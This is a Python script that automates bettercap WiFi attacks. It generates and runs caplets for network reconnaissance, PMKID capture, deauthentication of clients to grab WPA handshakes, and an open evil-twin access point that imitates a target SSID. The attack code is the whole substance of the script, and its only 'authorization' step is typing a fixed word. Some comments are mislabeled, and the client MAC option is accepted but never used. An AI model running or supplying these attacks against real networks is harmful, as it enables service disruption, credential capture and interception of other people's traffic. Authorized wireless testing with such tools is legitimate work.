#!/usr/bin/env python3
"""
Bettercap Automation Wrapper
Automates bettercap workflows for WiFi security testing
AUTHORIZED USE ONLY

Bettercap: https://www.bettercap.org/
"""

import os
import sys
import subprocess
import argparse
from pathlib import Path
from datetime import datetime
from colorama import Fore, Style, init
import tempfile
import time

init(autoreset=True)


class BettercapAutomation:
    """Automate bettercap for WiFi security testing"""
    
    def __init__(self, interface: str, output_dir: str = "captures"):
        self.interface = interface
        self.output_dir = output_dir
        os.makedirs(output_dir, exist_ok=True)
        
    def check_bettercap(self) -> bool:
        """Check if bettercap is installed"""
        if not self._command_exists('bettercap'):
            print(f"{Fore.RED}[!] Bettercap not installed")
            print(f"{Fore.YELLOW}[*] Install instructions:")
            print(f"{Fore.WHITE}    # Debian/Ubuntu/Kali:")
            print(f"{Fore.WHITE}    sudo apt install bettercap")
            print(f"{Fore.WHITE}    ")
            print(f"{Fore.WHITE}    # Or build from source:")
            print(f"{Fore.WHITE}    https://github.com/bettercap/bettercap")
            return False
        
        print(f"{Fore.GREEN}[+] Bettercap is installed")
        return True
    
    def _command_exists(self, command: str) -> bool:
        """Check if command exists"""
        return subprocess.run(
            ['which', command],
            capture_output=True
        ).returncode == 0
    
    def create_caplet_wifi_recon(self) -> str:
        """Create caplet for WiFi reconnaissance"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        caplet_file = f"{self.output_dir}/wifi_recon_{timestamp}.cap"
        
        caplet_content = f"""# WiFi Reconnaissance Caplet
# Scans for WiFi networks and clients

# Set interface
set wifi.interface {self.interface}

# Enable WiFi recon
wifi.recon on

# Show networks
wifi.show

# Log to file
set wifi.handshakes.file {self.output_dir}/handshakes_{timestamp}.pcap

# Enable deauthentication detector
set wifi.deauth.skip_broken true

# Keep running
sleep 300

# Show results
wifi.show
"""
        
        with open(caplet_file, 'w') as f:
            f.write(caplet_content)
        
        return caplet_file
    
    def create_caplet_pmkid_attack(self, bssid: str = None) -> str:
        """Create caplet for PMKID attack"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        caplet_file = f"{self.output_dir}/pmkid_attack_{timestamp}.cap"
        
        target = bssid if bssid else "all"
        
        caplet_content = f"""# PMKID Attack Caplet
# Clientless WPA/WPA2 attack

# Set interface
set wifi.interface {self.interface}

# Set output file for handshakes/PMKIDs
set wifi.handshakes.file {self.output_dir}/pmkid_{timestamp}.pcap

# Enable WiFi recon  
wifi.recon on

# Wait for networks to appear
sleep 10

# Associate with APs to request PMKID
{"wifi.assoc " + bssid if bssid else "wifi.assoc all"}

# Continue scanning for PMKIDs
sleep 290

# Show captured handshakes
wifi.show
"""
        
        with open(caplet_file, 'w') as f:
            f.write(caplet_content)
        
        return caplet_file
    
    def create_caplet_deauth(self, bssid: str, client: str = "FF:FF:FF:FF:FF:FF") -> str:
        """Create caplet for deauth attack"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        caplet_file = f"{self.output_dir}/deauth_{timestamp}.cap"
        
        caplet_content = f"""# Deauthentication Attack Caplet
# Deauth clients to capture handshakes

# Set interface
set wifi.interface {self.interface}

# Set handshake output
set wifi.handshakes.file {self.output_dir}/handshake_{timestamp}.pcap

# Enable WiFi recon
wifi.recon on

# Wait for target to appear
sleep 5

# Deauth specific client from AP
# bssid: {bssid}
# client: {client}
wifi.deauth {bssid}

# Continue capturing
sleep 30

# Show results
wifi.show
"""
        
        with open(caplet_file, 'w') as f:
            f.write(caplet_content)
        
        return caplet_file
    
    def create_caplet_evil_twin(self, target_ssid: str, channel: int) -> str:
        """Create caplet for evil twin AP"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        caplet_file = f"{self.output_dir}/evil_twin_{timestamp}.cap"
        
        caplet_content = f"""# Evil Twin AP Caplet
# Creates rogue AP mimicking target network

# Set interface
set wifi.interface {self.interface}

# Configure fake AP
set wifi.ap.ssid "{target_ssid}"
set wifi.ap.channel {channel}
set wifi.ap.encryption false

# Start fake AP
wifi.recon off
wifi.ap

# Log connections
events.stream on

# Run for 5 minutes
sleep 300

# Stop AP
wifi.ap off
"""
        
        with open(caplet_file, 'w') as f:
            f.write(caplet_content)
        
        return caplet_file
    
    def run_caplet(self, caplet_file: str, interactive: bool = False):
        """Run a bettercap caplet"""
        if not os.path.exists(caplet_file):
            print(f"{Fore.RED}[!] Caplet file not found: {caplet_file}")
            return
        
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.CYAN}Running Bettercap Caplet")
        print(f"{Fore.CYAN}{'='*70}")
        print(f"{Fore.WHITE}Caplet: {caplet_file}")
        print(f"{Fore.WHITE}Interface: {self.interface}\n")
        
        print(f"{Fore.YELLOW}[*] Starting bettercap...")
        print(f"{Fore.YELLOW}[*] Press Ctrl+C to stop\n")
        
        cmd = ['sudo', 'bettercap', '-iface', self.interface]
        
        if not interactive:
            cmd.extend(['-caplet', caplet_file])
        else:
            cmd.extend(['-eval', f'include {caplet_file}'])
        
        try:
            subprocess.run(cmd)
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[*] Bettercap stopped by user")
    
    def interactive_mode(self):
        """Start bettercap in interactive mode"""
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.CYAN}Bettercap Interactive Mode")
        print(f"{Fore.CYAN}{'='*70}\n")
        
        print(f"{Fore.YELLOW}[*] Common commands:")
        print(f"{Fore.WHITE}  wifi.recon on          - Start WiFi scanning")
        print(f"{Fore.WHITE}  wifi.show              - Show discovered networks")
        print(f"{Fore.WHITE}  wifi.deauth [BSSID]    - Deauth attack")
        print(f"{Fore.WHITE}  wifi.assoc [BSSID]     - PMKID attack")
        print(f"{Fore.WHITE}  help                   - Show all commands")
        print(f"{Fore.WHITE}  exit                   - Quit\n")
        
        try:
            subprocess.run([
                'sudo', 'bettercap',
                '-iface', self.interface
            ])
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[*] Exiting...")


def main():
    """Main execution"""
    parser = argparse.ArgumentParser(
        description='Bettercap Automation - Authorized Testing Only'
    )
    parser.add_argument(
        '--interface', '-i',
        required=True,
        help='Wireless interface'
    )
    parser.add_argument(
        '--action', '-a',
        choices=['recon', 'pmkid', 'deauth', 'evil-twin', 'interactive', 'custom'],
        required=True,
        help='Automation workflow'
    )
    parser.add_argument(
        '--bssid', '-b',
        help='Target BSSID'
    )
    parser.add_argument(
        '--ssid', '-e',
        help='Target SSID'
    )
    parser.add_argument(
        '--channel', '-c',
        type=int,
        help='WiFi channel'
    )
    parser.add_argument(
        '--client',
        default='FF:FF:FF:FF:FF:FF',
        help='Client MAC (for deauth, default: broadcast)'
    )
    parser.add_argument(
        '--caplet',
        help='Custom caplet file to run'
    )
    
    args = parser.parse_args()
    
    auto = BettercapAutomation(args.interface)
    
    # Check bettercap
    if not auto.check_bettercap():
        sys.exit(1)
    
    print(f"\n{Fore.RED}{'='*70}")
    print(f"{Fore.RED}AUTHORIZATION REQUIRED")
    print(f"{Fore.RED}{'='*70}\n")
    print(f"{Fore.WHITE}Type 'AUTHORIZED' to proceed: {Fore.RESET}", end='')
    
    if input().strip() != 'AUTHORIZED':
        print(f"{Fore.RED}[!] Not authorized")
        sys.exit(1)
    
    # Execute action
    if args.action == 'recon':
        caplet = auto.create_caplet_wifi_recon()
        print(f"{Fore.GREEN}[+] Created caplet: {caplet}")
        auto.run_caplet(caplet)
    
    elif args.action == 'pmkid':
        caplet = auto.create_caplet_pmkid_attack(args.bssid)
        print(f"{Fore.GREEN}[+] Created caplet: {caplet}")
        auto.run_caplet(caplet)
    
    elif args.action == 'deauth':
        if not args.bssid:
            print(f"{Fore.RED}[!] --bssid required")
            sys.exit(1)
        
        caplet = auto.create_caplet_deauth(args.bssid, args.client)
        print(f"{Fore.GREEN}[+] Created caplet: {caplet}")
        auto.run_caplet(caplet)
    
    elif args.action == 'evil-twin':
        if not args.ssid or not args.channel:
            print(f"{Fore.RED}[!] --ssid and --channel required")
            sys.exit(1)
        
        caplet = auto.create_caplet_evil_twin(args.ssid, args.channel)
        print(f"{Fore.GREEN}[+] Created caplet: {caplet}")
        auto.run_caplet(caplet)
    
    elif args.action == 'interactive':
        auto.interactive_mode()
    
    elif args.action == 'custom':
        if not args.caplet:
            print(f"{Fore.RED}[!] --caplet required")
            sys.exit(1)
        
        auto.run_caplet(args.caplet)


if __name__ == '__main__':
    main()
